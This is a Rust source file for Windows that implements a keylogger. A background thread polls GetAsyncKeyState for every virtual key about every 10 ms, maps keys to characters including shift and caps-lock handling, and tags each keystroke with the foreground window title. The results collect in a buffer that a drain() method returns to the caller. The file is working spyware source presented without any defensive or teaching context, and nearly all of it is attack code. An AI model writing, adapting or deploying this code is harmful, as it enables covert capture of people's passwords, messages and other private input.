use std::sync::{
    atomic::{AtomicBool, Ordering},
    Arc, Mutex,
};
use windows_sys::Win32::UI::Input::KeyboardAndMouse::*;
use windows_sys::Win32::UI::WindowsAndMessaging::*;

pub struct Keylogger {
    buffer: Arc<Mutex<String>>,
    running: Arc<AtomicBool>,
}

impl Keylogger {
    pub fn new() -> Self {
        Keylogger {
            buffer: Arc::new(Mutex::new(String::new())),
            running: Arc::new(AtomicBool::new(false)),
        }
    }

    pub fn start(&self) -> std::thread::JoinHandle<()> {
        let buf = Arc::clone(&self.buffer);
        let run = Arc::clone(&self.running);
        run.store(true, Ordering::SeqCst);
        std::thread::spawn(move || {
            let mut prev = [0i16; 256];
            while run.load(Ordering::SeqCst) {
                for vk in 8u32..255 {
                    let state = unsafe { GetAsyncKeyState(vk as i32) };
                    if state & 1 != 0 && prev[vk as usize] & 1 == 0 {
                        let k = vk_str(vk);
                        if !k.is_empty() {
                            if let Ok(mut b) = buf.lock() {
                                let title = get_title();
                                b.push_str(&format!("[{}] {}\n", title, k));
                            }
                        }
                    }
                    prev[vk as usize] = state;
                }
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
        })
    }

    #[allow(dead_code)]
    pub fn stop(&self) {
        self.running.store(false, Ordering::SeqCst);
    }

    pub fn drain(&self) -> String {
        if let Ok(mut b) = self.buffer.lock() {
            std::mem::take(&mut *b)
        } else {
            String::new()
        }
    }
}

fn get_title() -> String {
    unsafe {
        let hwnd = GetForegroundWindow();
        let mut buf = [0u16; 256];
        let len = GetWindowTextW(hwnd, buf.as_mut_ptr(), 256);
        String::from_utf16_lossy(&buf[..len as usize])
    }
}

fn vk_str(vk: u32) -> String {
    match vk {
        0x08 => "[BS]".into(),
        0x09 => "[TAB]".into(),
        0x0D => "[ENTER]".into(),
        0x1B => "[ESC]".into(),
        0x20 => " ".into(),
        0x2E => "[DEL]".into(),
        0x30..=0x39 => (vk as u8 as char).to_string(),
        0x41..=0x5A => {
            let caps = unsafe { GetKeyState(VK_CAPITAL as i32) & 1 != 0 };
            let shift =
                unsafe { GetAsyncKeyState(VK_SHIFT as i32) as u16 & 0x8000 != 0 };
            let c = vk as u8 as char;
            if caps ^ shift {
                c.to_uppercase().to_string()
            } else {
                c.to_lowercase().to_string()
            }
        }
        0xBA => ";".into(),
        0xBB => "=".into(),
        0xBC => ",".into(),
        0xBD => "-".into(),
        0xBE => ".".into(),
        0xBF => "/".into(),
        _ => String::new(),
    }
}
